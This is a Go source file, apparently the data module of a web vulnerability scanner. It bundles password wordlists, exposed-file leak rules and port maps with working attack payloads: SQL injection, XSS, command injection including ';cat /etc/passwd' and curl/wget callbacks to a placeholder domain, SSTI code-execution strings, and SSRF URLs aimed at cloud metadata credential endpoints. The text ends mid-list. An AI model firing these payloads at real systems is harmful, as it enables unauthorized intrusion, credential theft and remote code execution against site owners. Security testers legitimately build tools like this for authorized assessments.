package main

import (
	"embed"
	"encoding/json"
	"fmt"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"

	"gopkg.in/yaml.v3"
)

//go:embed data/cms_vulns.json
var cmsVulnsRaw []byte

//go:embed payload_seeds/*.yml
var seedFS embed.FS

//go:embed wordlists/*.txt
var wordlistFS embed.FS

// --- payload seeds (YAML) ---------------------------------------------------

type payloadSeedEntry struct {
	Raw       string
	Indicator string
	Type      string
	DBMS      string
	Threshold float64
	Ctx       []string
}

var (
	seedOnce sync.Once
	seedIdx  = map[string]map[string][]payloadSeedEntry{}
)

func loadSeeds() {
	seedOnce.Do(func() {
		entries, err := seedFS.ReadDir("payload_seeds")
		if err != nil {
			return
		}
		for _, de := range entries {
			if de.IsDir() || !strings.HasSuffix(de.Name(), ".yml") {
				continue
			}
			b, err := seedFS.ReadFile("payload_seeds/" + de.Name())
			if err != nil {
				continue
			}
			var doc yaml.Node
			if err := yaml.Unmarshal(b, &doc); err != nil || len(doc.Content) == 0 {
				continue
			}
			root := doc.Content[0]
			seeds := yamlMapLookup(root, "seeds")
			if seeds == nil || seeds.Kind != yaml.MappingNode {
				continue
			}
			for i := 0; i+1 < len(seeds.Content); i += 2 {
				family := seeds.Content[i].Value
				famNode := seeds.Content[i+1]
				if famNode.Kind != yaml.MappingNode {
					continue
				}
				for j := 0; j+1 < len(famNode.Content); j += 2 {
					cat := famNode.Content[j].Value
					catNode := famNode.Content[j+1]
					if catNode.Kind != yaml.SequenceNode {
						continue
					}
					for _, item := range catNode.Content {
						if item.Kind != yaml.MappingNode {
							continue
						}
						var e payloadSeedEntry
						for k := 0; k+1 < len(item.Content); k += 2 {
							key := item.Content[k].Value
							val := item.Content[k+1]
							switch key {
							case "raw":
								e.Raw = val.Value
							case "indicator":
								e.Indicator = val.Value
							case "type":
								e.Type = val.Value
							case "dbms":
								e.DBMS = val.Value
							case "threshold":
								e.Threshold, _ = strconv.ParseFloat(val.Value, 64)
							case "ctx":
								if val.Kind == yaml.SequenceNode {
									for _, c := range val.Content {
										e.Ctx = append(e.Ctx, c.Value)
									}
								} else if val.Value != "" {
									e.Ctx = []string{val.Value}
								}
							}
						}
						if e.Raw == "" {
							continue
						}
						if seedIdx[family] == nil {
							seedIdx[family] = map[string][]payloadSeedEntry{}
						}
						seedIdx[family][cat] = append(seedIdx[family][cat], e)
					}
				}
			}
		}
	})
}

func yamlMapLookup(n *yaml.Node, key string) *yaml.Node {
	if n == nil || n.Kind != yaml.MappingNode {
		return nil
	}
	for i := 0; i+1 < len(n.Content); i += 2 {
		if n.Content[i].Value == key {
			return n.Content[i+1]
		}
	}
	return nil
}

// seedEntries returns seed payloads for a family across categories. If ctx is
// non-empty, entries tagged for a different context are skipped.
func seedEntries(family, ctx string, categories ...string) []payloadSeedEntry {
	loadSeeds()
	fam := seedIdx[family]
	if fam == nil {
		return nil
	}
	if len(categories) == 0 {
		for c := range fam {
			categories = append(categories, c)
		}
		sort.Strings(categories)
	}
	var out []payloadSeedEntry
	for _, cat := range categories {
		for _, e := range fam[cat] {
			if ctx != "" && len(e.Ctx) > 0 && !containsAnyFold(strings.Join(e.Ctx, ","), ctx, "all") {
				continue
			}
			out = append(out, e)
		}
	}
	return out
}

func seedRaws(family, ctx string, categories ...string) []string {
	entries := seedEntries(family, ctx, categories...)
	out := make([]string, 0, len(entries))
	for _, e := range entries {
		out = append(out, e.Raw)
	}
	return dedupeStrings(out)
}

func seedIndicators(family, ctx string, categories ...string) []payloadSeedEntry {
	var out []payloadSeedEntry
	for _, e := range seedEntries(family, ctx, categories...) {
		if e.Indicator != "" || e.Type != "" || e.DBMS != "" {
			out = append(out, e)
		}
	}
	return out
}

// --- embedded wordlists -----------------------------------------------------

var bundledNames = []string{"top_users", "top_passwords", "top_passwords_cn"}

func bundledWordlist(name string) ([]string, error) {
	name = strings.TrimSuffix(strings.TrimSpace(name), ".txt")
	switch name {
	case "top_users", "top_passwords", "top_passwords_cn":
	default:
		return nil, invalidArgs("未知内置字典: " + name)
	}
	b, err := wordlistFS.ReadFile("wordlists/" + name + ".txt")
	if err != nil {
		return nil, invalidArgs("内置字典不可读: " + name)
	}
	var out []string
	for _, line := range strings.Split(string(b), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		out = append(out, line)
	}
	return out, nil
}

// --- CMS vulnerability database ---------------------------------------------

type cmsVersionInfo struct {
	Detect []string          `json:"detect"`
	Vulns  []json.RawMessage `json:"vulns"`
}

type cmsProduct struct {
	Description string                    `json:"description"`
	Versions    map[string]cmsVersionInfo `json:"versions"`
	Generic     []json.RawMessage         `json:"generic"`
}

var (
	cmsOnce    sync.Once
	cmsDB      map[string]cmsProduct
	cmsDBError error
)

func loadCMSDB() (map[string]cmsProduct, error) {
	cmsOnce.Do(func() {
		cmsDB = map[string]cmsProduct{}
		cmsDBError = json.Unmarshal(cmsVulnsRaw, &cmsDB)
	})
	return cmsDB, cmsDBError
}

// --- port/service data ------------------------------------------------------

var serviceNames = map[int]string{
	21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS", 80: "HTTP",
	110: "POP3", 111: "RPC", 135: "MSRPC", 139: "NetBIOS", 143: "IMAP",
	161: "SNMP", 389: "LDAP", 443: "HTTPS", 445: "SMB", 465: "SMTPS",
	500: "IKE", 514: "Syslog", 587: "SMTP Submission", 636: "LDAPS",
	993: "IMAPS", 995: "POP3S", 1080: "SOCKS", 1433: "MSSQL", 1521: "Oracle",
	2049: "NFS", 2375: "Docker", 2376: "Docker TLS", 2433: "MSSQL", 2483: "Oracle",
	3306: "MySQL", 3389: "RDP", 3690: "SVN", 4333: "MSSQL", 4444: "Metasploit",
	4848: "GlassFish", 5000: "Flask/UPnP", 5432: "PostgreSQL", 5555: "Android ADB",
	5800: "VNC HTTP", 5900: "VNC", 5984: "CouchDB", 5985: "WinRM HTTP",
	5986: "WinRM HTTPS", 6379: "Redis", 6443: "Kubernetes API", 7001: "WebLogic",
	7002: "WebLogic SSL", 7070: "Tomcat", 7199: "Cassandra", 8000: "HTTP-alt",
	8001: "HTTP-alt", 8009: "AJP", 8080: "HTTP-proxy", 8081: "HTTP-alt",
	8082: "HTTP-alt", 8083: "HTTP-alt", 8084: "HTTP-alt", 8085: "HTTP-alt",
	8086: "InfluxDB", 8087: "HTTP-alt", 8088: "HTTP-alt", 8089: "Splunk",
	8090: "HTTP-alt", 8161: "ActiveMQ", 8200: "Vault", 8443: "HTTPS-alt",
	8448: "Matrix", 8500: "Consul", 8686: "JMX", 8761: "Eureka", 8888: "HTTP-alt",
	9000: "Hadoop NameNode", 9001: "Hadoop ResourceManager", 9042: "Cassandra CQL",
	9090: "Prometheus", 9092: "Kafka", 9100: "Node Exporter", 9160: "Cassandra Thrift",
	9200: "Elasticsearch", 9300: "Elasticsearch Transport", 9418: "Git",
	9443: "HTTPS-alt", 9600: "Logstash", 9876: "HTTP-alt", 9999: "HTTP-alt",
	10000: "Webmin", 11211: "Memcached", 15672: "RabbitMQ Management",
	16010: "HBase", 16379: "Redis-alt", 17000: "HTTP-alt", 18080: "HTTP-alt",
	19000: "HTTP-alt", 20000: "HTTP-alt", 23333: "HTTP-alt", 25565: "Minecraft",
	27017: "MongoDB", 27018: "MongoDB Web", 28017: "MongoDB HTTP", 30000: "HTTP-alt",
	31337: "BackOrifice", 32764: "Router", 32768: "Statd", 37777: "Tandberg",
	39295: "HTTP-alt", 49152: "Windows RPC", 50000: "HTTP-alt",
	50070: "HDFS NameNode", 50075: "HDFS DataNode",
}

func commonPortList() []int {
	out := make([]int, 0, len(serviceNames))
	for p := range serviceNames {
		out = append(out, p)
	}
	sort.Ints(out)
	return out
}

func serviceName(port int) string {
	if n, ok := serviceNames[port]; ok {
		return n
	}
	return ""
}

// --- directory / path wordlists ---------------------------------------------

var defaultDirPaths = []string{
	"admin", "administrator", "backup", "config", "conf", "db", "database", "log", "logs",
	"upload", "uploads", "download", "downloads", "api", "v1", "v2", "v3", "api/v1", "api/v2",
	".git", ".env", ".svn", ".hg", ".DS_Store", "robots.txt", "sitemap.xml", "crossdomain.xml",
	"wp-admin", "wp-content", "wp-includes", "wp-json", "phpinfo.php", "info.php", "test.php",
	"index.php", "index.html", "index.asp", "default.aspx", "login", "logout", "register",
	"signup", "signin", "dashboard", "panel", "cpanel", "whm", "manager", "management", "monitor",
	"status", "health", "healthcheck", "actuator", "actuator/health", "metrics", "prometheus",
	"grafana", "swagger", "swagger-ui", "api-docs", "api/documentation", "graphql", "graphiql",
	"playground", "ws", "wss", "socket.io", "sockjs", "static", "assets", "public", "dist", "build",
	"js", "css", "img", "images", "fonts", "template", "templates", "view", "views", "cache",
	"tmp", "temp", "data", "storage", "mail", "email", "contact", "feedback", "search", "suggest",
	"autocomplete", "proxy", "gateway", "tunnel", "relay", "webservice", "service", "services",
	"soap", "rest", "restful", "api/rest", "api/soap", "oauth", "oauth2", "oidc", "saml",
	"callback", "webhook", "hook", "test", "tests", "testing", "stage", "staging", "dev",
	"development", "local", "localhost", "beta", "alpha", "demo", "sandbox", "doc", "docs",
	"documentation", "readme", "changelog", "CHANGELOG", "CHANGES", "license", "LICENSE",
	"COPYING", "install", "setup", "configure", "migrate", "upgrade", "update", "patch", "fix",
	"report", "reports", "analytics", "statistics", "export", "import", "xmlrpc.php", "wp-cron.php",
	"wp-login.php", "adm", "mod", "sys", "system", "shell", "cmd", "command", "exec", "run",
	"phpMyAdmin", "phpmyadmin", "pma", "server-status", "server-info", "cgi-bin", "cgi", "fcgi",
	".aws", ".azure", ".gcp", ".credentials", "Dockerfile", "docker-compose.yml", "Jenkinsfile",
	".travis.yml", ".gitlab-ci.yml", "composer.json", "composer.lock", "package.json",
	"package-lock.json", "yarn.lock", "Gemfile", "Gemfile.lock", "requirements.txt", "Pipfile",
	"Pipfile.lock", "go.mod", "go.sum", "Cargo.toml", "build.gradle", "pom.xml", ".classpath",
	"web.xml", "application.properties", "application.yml", "bootstrap.properties",
	"log4j.properties", "log4j2.xml", "haproxy.cfg", "nginx.conf", ".htaccess", "config.php",
	"config.php.bak", "config.php.old", "database.php", "db.php", "conn.php", "settings.php",
	"wp-config.php", "config.js", "config.json", "config.yml", "local.xml", "core_config.php",
}

var defaultDirExtensions = []string{
	"", ".php", ".asp", ".aspx", ".jsp", ".do", ".action", ".json", ".xml", ".yaml", ".yml",
	".txt", ".html", ".bak", ".old", ".orig", ".swp", ".swo", ".save",
}

var getParamCandidates = []string{
	"id", "page", "file", "url", "cmd", "q", "search", "name", "user", "type", "category",
	"sort", "order", "limit", "offset", "filter", "action", "method", "token", "lang", "locale",
	"debug", "test", "template", "view", "include", "path", "dir", "download", "read", "show",
	"edit", "delete", "do", "exec", "run", "pid", "uid", "gid", "role", "admin", "config",
	"setting", "mode", "tab", "section", "step", "state", "status", "format", "output",
	"callback", "redirect", "next", "return", "referer", "source", "target",
}

var postParamCandidates = []string{
	"username", "password", "pass", "email", "user", "login", "token", "csrf", "csrf_token",
	"_token", "authenticity_token", "name", "first_name", "last_name", "phone", "address",
	"message", "comment", "content", "title", "description", "command", "cmd", "code", "data",
	"file", "filename", "path", "url", "id", "type", "action", "role", "is_admin", "admin",
	"price", "amount", "quantity", "total", "discount", "coupon", "redirect", "next", "callback",
}

// --- fingerprint data -------------------------------------------------------

type techSignature struct {
	Name    string
	Headers []string // lowercase name: substring in header value or "name:value"
	Body    []string // lowercase body substrings
}

var techSignatures = []techSignature{
	{Name: "WordPress", Headers: []string{"x-powered-by: wordpress"}, Body: []string{"/wp-content/", "/wp-includes/", "wp-json"}},
	{Name: "Drupal", Headers: []string{"x-generator: drupal", "x-drupal-cache"}, Body: []string{"drupal.js", "sites/default/files"}},
	{Name: "Joomla", Headers: []string{}, Body: []string{"/media/jui/", "joomla!", "option=com_"}},
	{Name: "Nginx", Headers: []string{"server: nginx"}, Body: []string{"nginx"}},
	{Name: "Apache", Headers: []string{"server: apache"}, Body: []string{"apache tomcat", "apache/"}},
	{Name: "IIS", Headers: []string{"server: microsoft-iis"}, Body: []string{"iis windows server"}},
	{Name: "Tomcat", Headers: []string{}, Body: []string{"apache tomcat", "tomcat manager"}},
	{Name: "Spring Boot", Headers: []string{}, Body: []string{"whitelabel error page", "spring boot"}},
	{Name: "Laravel", Headers: []string{}, Body: []string{"laravel_session", "laravel"}},
	{Name: "ThinkPHP", Headers: []string{"x-powered-by: thinkphp"}, Body: []string{"thinkphp", "/index.php/home/"}},
	{Name: "Django", Headers: []string{}, Body: []string{"csrfmiddlewaretoken", "django"}},
	{Name: "Flask", Headers: []string{"server: werkzeug"}, Body: []string{"werkzeug"}},
	{Name: "Express", Headers: []string{"x-powered-by: express"}, Body: []string{}},
	{Name: "PHP", Headers: []string{"x-powered-by: php"}, Body: []string{".php"}},
	{Name: "ASP.NET", Headers: []string{"x-powered-by: asp.net", "x-aspnet-version"}, Body: []string{"__viewstate", "aspnet"}},
	{Name: "React", Headers: []string{}, Body: []string{"react-dom", "react.development.js", "data-reactroot"}},
	{Name: "Vue.js", Headers: []string{}, Body: []string{"vue.js", "vue.min.js", "__vue__"}},
	{Name: "Angular", Headers: []string{}, Body: []string{"ng-version", "angular.min.js"}},
	{Name: "Next.js", Headers: []string{"x-powered-by: next.js"}, Body: []string{"__next_data__", "/_next/static/"}},
	{Name: "Nuxt.js", Headers: []string{}, Body: []string{"__nuxt", "/_nuxt/"}},
	{Name: "jQuery", Headers: []string{}, Body: []string{"jquery.min.js", "jquery.js"}},
	{Name: "Bootstrap", Headers: []string{}, Body: []string{"bootstrap.min.css", "bootstrap.js"}},
	{Name: "Cloudflare", Headers: []string{"server: cloudflare", "cf-ray"}, Body: []string{}},
	{Name: "Grafana", Headers: []string{}, Body: []string{"grafana", "grafana-app"}},
	{Name: "Jenkins", Headers: []string{"x-jenkins"}, Body: []string{"jenkins", "hudson"}},
	{Name: "Kibana", Headers: []string{}, Body: []string{"kibana", "kbn-injected-metadata"}},
	{Name: "Elasticsearch", Headers: []string{}, Body: []string{"\"cluster_name\"", "you know, for search"}},
	{Name: "phpMyAdmin", Headers: []string{}, Body: []string{"phpmyadmin", "pma_username"}},
	{Name: "GitLab", Headers: []string{}, Body: []string{"gitlab", "gon.gitlab_url"}},
	{Name: "Jenkins", Headers: []string{"x-jenkins"}, Body: []string{"jenkins"}},
	{Name: "Swagger UI", Headers: []string{}, Body: []string{"swagger-ui", "swagger ui"}},
}

// --- leak scanner rules -----------------------------------------------------

type leakRule struct {
	Path     string
	Label    string
	Severity string
	Markers  []string
}

var leakRules = []leakRule{
	{"/.git/config", "git_config", "critical", []string{"repositoryformatversion", "[core]", "[remote "}},
	{"/.git/HEAD", "git_head", "critical", []string{"ref: refs/"}},
	{"/.git/index", "git_index", "high", []string{"DIRC"}},
	{"/.git/packed-refs", "git_packed_refs", "high", []string{"ref: ", "packed-refs"}},
	{"/.git/logs/HEAD", "git_logs", "medium", []string{"commit ", "checkout:"}},
	{"/.env", "env", "critical", []string{"DB_PASSWORD", "MYSQL_", "APP_KEY", "SECRET", "PASSWORD=", "ACCESS_KEY"}},
	{"/.env.bak", "env_bak", "critical", []string{"DB_PASSWORD", "MYSQL_", "APP_KEY", "SECRET", "PASSWORD="}},
	{"/.env.production", "env_production", "critical", []string{"DB_PASSWORD", "MYSQL_", "APP_KEY", "SECRET", "PASSWORD="}},
	{"/.env.local", "env_local", "high", []string{"DB_PASSWORD", "SECRET", "PASSWORD="}},
	{"/.svn/entries", "svn_entries", "high", []string{"https://", "file://", "dir"}},
	{"/.svn/wc.db", "svn_wc_db", "high", []string{"SQLite format 3"}},
	{"/.DS_Store", "ds_store", "medium", []string{"Bud1"}},
	{"/phpinfo.php", "phpinfo", "high", []string{"phpinfo()", "PHP Version "}},
	{"/swagger-ui.html", "swagger_ui", "medium", []string{"Swagger UI", "swagger-ui/dist", "swagger-ui.css"}},
	{"/swagger/index.html", "swagger_ui", "medium", []string{"Swagger UI", "swagger-ui/dist", "swagger-ui.css"}},
	{"/v2/api-docs", "swagger_json", "medium", []string{"\"swagger\"", "\"info\"", "\"paths\""}},
	{"/v3/api-docs", "openapi_v3", "medium", []string{"\"openapi\"", "\"paths\""}},
	{"/api-docs", "api_docs", "medium", []string{"\"openapi\"", "\"paths\"", "\"swagger\""}},
	{"/openapi.json", "openapi", "medium", []string{"\"openapi\"", "\"paths\"", "\"info\""}},
	{"/swagger.json", "swagger_json", "medium", []string{"\"swagger\"", "\"paths\""}},
	{"/actuator", "actuator", "medium", []string{"\"_links\"", "\"self\""}},
	{"/actuator/health", "actuator_health", "low", []string{"\"status\"", "UP"}},
	{"/actuator/env", "actuator_env", "high", []string{"spring.datasource", "java.home", "systemProperties"}},
	{"/server-status", "server_status", "medium", []string{"Apache Server Status", "Server Version"}},
	{"/backup.zip", "backup_zip", "high", []string{"PK\x03\x04"}},
	{"/backup.tar.gz", "backup_targz", "high", []string{"ustar"}},
	{"/www.zip", "www_zip", "high", []string{"PK\x03\x04"}},
	{"/db.sql", "db_sql", "high", []string{"CREATE TABLE", "INSERT INTO", "DROP TABLE"}},
	{"/dump.sql", "dump_sql", "high", []string{"CREATE TABLE", "INSERT INTO", "DROP TABLE"}},
	{"/backup.sql", "backup_sql", "high", []string{"CREATE TABLE", "INSERT INTO", "DROP TABLE"}},
	{"/robots.txt", "robots", "info", []string{"Disallow:", "Sitemap:"}},
	{"/.htaccess", "htaccess", "medium", []string{"RewriteEngine", "RewriteRule"}},
	{"/web.config", "web_config", "medium", []string{"<configuration", "<system.webServer>"}},
	{"/phpinfo", "phpinfo", "high", []string{"phpinfo()", "PHP Version "}},
	{"/config.php.bak", "config_backup", "high", []string{"DB_PASSWORD", "<?php", "password"}},
	{"/application-prod.yml", "spring_config", "high", []string{"datasource", "password"}},
	{"/application.yml", "spring_config", "medium", []string{"datasource", "spring:"}},
}

// --- SQL injection data -----------------------------------------------------

type namedPattern struct {
	Re   string
	Name string
}

var sqlErrorPatterns = []namedPattern{
	{`SQL syntax.*MySQL`, "MySQL"},
	{`you have an error in your sql syntax`, "MySQL"},
	{`near '.*' at line`, "MySQL"},
	{`mysql_`, "MySQL"},
	{`Warning.*mysql_.*`, "MySQL"},
	{`MySQLSyntaxErrorException`, "MySQL"},
	{`valid MySQL result`, "MySQL"},
	{`check the manual that corresponds to your (MySQL|MariaDB) server`, "MySQL"},
	{`Unknown column '[^']+' in 'field list'`, "MySQL"},
	{`Microsoft OLE DB.*SQL Server`, "MSSQL"},
	{`Unclosed quotation mark after the character string`, "MSSQL"},
	{`mssql_query\(\)`, "MSSQL"},
	{`SQL Server.*Driver.*SQL`, "MSSQL"},
	{`Driver.*SQL Server`, "MSSQL"},
	{`SQL Server.*[0-9a-fA-F]{8}`, "MSSQL"},
	{`PSQLException`, "PostgreSQL"},
	{`PostgreSQL.*ERROR`, "PostgreSQL"},
	{`Warning.*\Wpgsql\W`, "PostgreSQL"},
	{`valid PostgreSQL result`, "PostgreSQL"},
	{`PG::SyntaxError`, "PostgreSQL"},
	{`SQLite/JDBCDriver`, "SQLite"},
	{`SQLite.Exception`, "SQLite"},
	{`System.Data.SQLite`, "SQLite"},
	{`SQLite3::SQLException`, "SQLite"},
	{`SqlException`, "MSSQL"},
	{`System\.Data\.SqlClient`, "MSSQL"},
	{`Msg \d+, Level \d+`, "MSSQL"},
	{`Conversion failed when converting`, "MSSQL"},
	{`Incorrect syntax near`, "MSSQL"},
	{`Invalid column name`, "MSSQL"},
	{`Must declare the scalar variable`, "MSSQL"},
	{`String or binary data would be truncated`, "MSSQL"},
	{`Microsoft ODBC SQL Server Driver`, "MSSQL"},
	{`Unclosed quotation mark before the character string`, "MSSQL"},
	{`ERROR:\s*line \d+`, "PostgreSQL"},
	{`Query failed: ERROR`, "PostgreSQL"},
	{`psycopg`, "PostgreSQL"},
	{`pg_query\(\)`, "PostgreSQL"},
	{`ORA-[0-9]{5}`, "Oracle"},
	{`Oracle.*Driver`, "Oracle"},
	{`java\.sql\.SQLException`, ""},
	{`SQLiteJDBC`, "SQLite"},
	{`android\.database\.sqlite`, "SQLite"},
	{`sqlite3\.OperationalError`, "SQLite"},
	{`near \"?: syntax error`, "SQLite"},
	{`Unclosed quotation mark`, "MySQL"},
	{`unclosed quotation mark`, "MySQL"},
	{`Unterminated string literal`, "MySQL"},
	{`quoted string not properly terminated`, "MySQL"},
	{`Syntax error or access violation`, "MySQL"},
	{`mysql_fetch`, "MySQL"},
	{`mysqli_fetch`, "MySQL"},
	{`supplied argument is not a valid MySQL`, "MySQL"},
	{`Division by zero.*SQL`, ""},
	{`Data truncated`, ""},
	{`Column count doesn't match`, ""},
	{`Table '[^']+' doesn't exist`, ""},
}

var sqlErrorPayloads = []string{
	"'", "''", "\"", "1'", "1\"", "1'\"", ")",
	"' OR '1'='1", "' OR 1=1-- -", "' OR 1=1#", "' OR 1=1/*",
	"\" OR \"1\"=\"1", "1' AND '1'='1", "1' AND '1'='2",
	"1 OR 1=1", "1 AND 1=2", "1' OR 'a'='a", "1') OR ('1'='1",
	"' AND 1=CONVERT(int, @@version)-- ",
}

var sqlBoolTruePayloads = []string{
	"1' AND '1'='1", "1' AND 1=1-- -", "1 AND 1=1", "' OR '1'='1'-- -",
	"1' OR 1=1-- -", "\" OR 1=1-- -", "1) AND (1=1", "' AND 'x'='x",
}

var sqlBoolFalsePayloads = []string{
	"1' AND '1'='2", "1' AND 1=2-- -", "1 AND 1=2", "' OR '1'='2'-- -",
	"1' OR 1=2-- -", "\" OR 1=2-- -", "1) AND (1=2", "' AND 'x'='y",
}

var sqlTimePayloads = map[string][]string{
	"mysql": {
		"1' AND SLEEP(2)-- -", "1 AND SLEEP(2)", "' OR SLEEP(2)-- -", "1' OR SLEEP(2)#",
	},
	"postgresql": {
		"1' AND pg_sleep(2)-- -", "1; SELECT pg_sleep(2)--", "' OR (SELECT 1 FROM pg_sleep(2))--",
	},
	"mssql": {
		"1'; WAITFOR DELAY '0:0:2'--", "1' AND 1=1; WAITFOR DELAY '0:0:2'--",
	},
	"oracle": {
		"1' AND dbms_pipe.receive_message(('a'),2)-- -", "1' AND 1=1 AND dbms_pipe.receive_message(('a'),2)--",
	},
	"sqlite": {
		"1' AND randomblob(100000000)--", "1 AND 1=1 AND randomblob(100000000)--",
	},
}

var sqlUnionPayloads = []string{
	"' UNION SELECT NULL-- -", "' UNION SELECT NULL,NULL-- -", "' UNION SELECT NULL,NULL,NULL-- -",
	"' UNION SELECT NULL,NULL,NULL,NULL-- -", "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -",
	"\" UNION SELECT NULL,NULL,NULL-- -", "1 UNION SELECT NULL,NULL,NULL-- -",
}

// --- XSS data ---------------------------------------------------------------

var xssPolyglots = []string{
	`"><svg onload=alert(1)>`, `'-alert(1)-'`, `\";alert(1);//`,
	`<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`,
	`<svg onload=alert(1)>`, `<body onload=alert(1)>`,
	`<input autofocus onfocus=alert(1)>`, `<details open ontoggle=alert(1)>`,
	`{{constructor.constructor("alert(1)")()}}`,
	`"><img src=x onerror=alert(1)>`, `'><img src=x onerror=alert(1)>`,
	`</title><script>alert(1)</script>`, `</textarea><script>alert(1)</script>`,
	`<img src=x onerror=alert(1)`,
}

var xssMutationPayloads = []string{
	`<noscript><p title="</noscript><img src=x onerror=alert(1)>">`,
	`<math><mtext><table><mglyph><style><!--</style><img src onerror=alert(1)>`,
	`<svg><p><style><img src=x onerror=alert(1)>`,
	`<select><style></select><img src=x onerror=alert(1)>`,
}

var xssTriggers = []string{
	"alert(1)", "onerror=", "onload=", "onfocus=", "ontoggle=", "onmouseover=",
	"prompt(", "confirm(", "javascript:alert", "<script>alert",
}

var xssAttrPayloads = []string{
	`" autofocus onfocus=alert(1) x="`, `' autofocus onfocus=alert(1) x='`,
	`" onmouseover=alert(1) x="`, `' onmouseover=alert(1) x='`,
	`" onload=alert(1) x="`, `' onclick=alert(1) x='`, `" ><img src=x onerror=alert(1)>`,
	`' ><svg onload=alert(1)>`,
}

var xssJSPayloads = []string{
	`';alert(1);//`, `";alert(1);//`, `</script><script>alert(1)</script>`,
	`\';alert(1);//`, `\";alert(1);//`, `javascript:alert(1)`,
}

var xssCommentPayloads = []string{
	`--><script>alert(1)</script>`, `--!><img src=x onerror=alert(1)>`,
	`--><svg onload=alert(1)>`,
}

var xssHTMLPayloads = []string{
	`<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`,
	`<body onload=alert(1)>`, `<details open ontoggle=alert(1)>`,
	`<input autofocus onfocus=alert(1)>`, `<iframe srcdoc="<script>alert(1)</script>">`,
	`<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>`,
	`<video><source onerror=alert(1)>`, `<a href=javascript:alert(1)>x</a>`,
}

// --- command injection data -------------------------------------------------

var cmdiIndicators = []namedPattern{
	{`uid=\d+\([\w]+\)`, "id_output"},
	{`gid=\d+\([\w]+\)`, "id_output"},
	{`groups?=\d+\([\w]+\)`, "id_output"},
	{`Microsoft Windows`, "os"},
	{`NT AUTHORITY`, "os"},
	{`root:[^:]+:\d+:\d+`, "passwd"},
	{`www-data`, "user"},
	{`bin/bash`, "shell"},
	{`bin/sh`, "shell"},
	{`cmd\.exe`, "os"},
	{`command not found`, "exec_error"},
	{`is not recognized`, "exec_error"},
	{`\d+ bytes from`, "network"},
	{`time[<=]\d+`, "network"},
	{`PING |ping statistics`, "network"},
	{`Linux`, "os"},
	{`DIR |dir.*Volume`, "directory"},
	{`total \d+`, "directory"},
	{`drwxr|xr-x`, "directory"},
	{`Name\s+---`, "windows_process"},
	{`TotalVirtualMemorySize`, "windows_wmic"},
	{`FreePhysicalMemory`, "windows_wmic"},
	{`ProcessorId`, "windows_wmic"},
	{`HostName|Domain|UserName`, "windows_env"},
	{`nt authority\\`, "windows_whoami"},
	{`Linux \w+ [\d.]+-`, "uname"},
	{`Darwin \w+`, "uname"},
	{`root@`, "user"},
}

var cmdiOutputPayloads = []string{
	`;id`, `|id`, `&id`, "`id`", `$(id)`, `;whoami`, `|whoami`, `&&whoami`, `|uname -a`,
	`;cat /etc/passwd`, `;echo cmdi_marker_7f3a`, `|echo cmdi_marker_7f3a`,
	`;ping -c 1 127.0.0.1`, `&ping -n 1 127.0.0.1`, `%0aid`,
}

var cmdiTimePayloads = []string{
	`;sleep 2`, `|sleep 2`, `&sleep 2`, `$(sleep 2)`, "`sleep 2`",
	`;ping -c 3 127.0.0.1`, `&ping -n 4 127.0.0.1`, `;sleep${IFS}2`,
}

var cmdiOOBPayloads = []string{
	`;curl http://{{DOMAIN}}/`, `;nslookup {{DOMAIN}}`, `;wget http://{{DOMAIN}}/`,
	`|curl http://{{DOMAIN}}/`, `$(curl http://{{DOMAIN}}/)`, `;ping -c 1 {{DOMAIN}}`,
}

// --- SSTI data --------------------------------------------------------------

var sstiPayloads = []string{
	`{{7*7}}`, `${7*7}`, `{{7*'7'}}`, `<%= 7*7 %>`, `#{7*7}`, `{7*7}`, `@(7*7)`,
	`${{7*7}}`, `{{"{0}".format(7*7)}}`, `{{7*7}}`, `${7*'7'}`,
	`{{config}}`, `{{self.__class__}}`, `{{request.application.__globals__}}`,
}

var sstiBlindPayloads = []string{
	`{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `{7*7}`, `#{7*7}`, `@(7*7)`,
}

var sstiEnginePatterns = map[string][]string{
	"jinja2":     {`\{\{999999\*999999\}\}`, `\{\{config\}\}`, `TemplateSyntaxError|UndefinedError`},
	"twig":       {`\{\{999999\*999999\}\}`, `TemplateSyntaxError|twig`},
	"freemarker": {`\$\{999999\*999999\}\}`, `freemarker`},
	"velocity":   {`\$\{999999\*999999\}\}`, `velocity`},
	"smarty":     {`\{999999\*999999\}`, `smarty`},
	"handlebars": {`\{\{999999\*999999\}\}`, `handlebars`},
	"mako":       {`\$\{999999\*999999\}\}`, `mako`},
	"tornado":    {`\{\{999999\*999999\}\}`, `tornado`},
	"django":     {`\{\{999999\*999999\}\}`, `django`},
	"angular":    {`\{\{999999\*999999\}\}`, `angular`},
	"erb":        {`<%= 999999\*999999 %>`, `erb`},
}

var sstiRCEPayloads = []string{
	`{{config.__class__.__init__.__globals__['os'].popen('id').read()}}`,
	`{{''.__class__.mro()[1].__subclasses__()}}`,
	`<%= system('id') %>`, `${T(java.lang.Runtime).getRuntime().exec('id')}`,
}

// --- SSRF data --------------------------------------------------------------

var ssrfEvidencePatterns = []string{
	`root:.*:0:0:`, `root:[^:]+:\d+:\d+`, `uid=\d+\([\w]+\)`, `gid=\d+\([\w]+\)`,
	`\[root\].*#!/bin/bash`, `ami-[a-z0-9]{17}`, `ami-id`, `instance-id`, `instance-type`,
	`local-hostname`, `local-ipv4`, `public-hostname`, `public-ipv4`, `security-credentials`,
	`iam/security-credentials`, `AWS_SECRET_ACCESS_KEY`, `AWS_ACCESS_KEY_ID`, `MetaData`,
	`user-data`, `<html><head><title>Bucket: `, `ListBucketResult`, `project-id`, `user-id`,
}

var ssrfURLs = []string{
	"file:///etc/passwd", "file:///c:/windows/win.ini",
	"http://169.254.169.254/latest/meta-data/",
	"http://169.254.169.254/latest/user-data/",
	"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
	"http://metadata.google.internal/computeMetadata/v1/",
	"http://127.0.0.1:22", "http://127.0.0.1:80", "http://127.0.0.1:443",
	"http://127.0.0.1:8080", "http://127.0.0.1:3306", "http://127.0.0.1:6379",
	"http://127.0.0.1:27017", "http://127.0.0.1:9200", "http://127.0.0.1:5432",
	"http://127.0.0.1:8000", "http://127.0.0.1:8443",
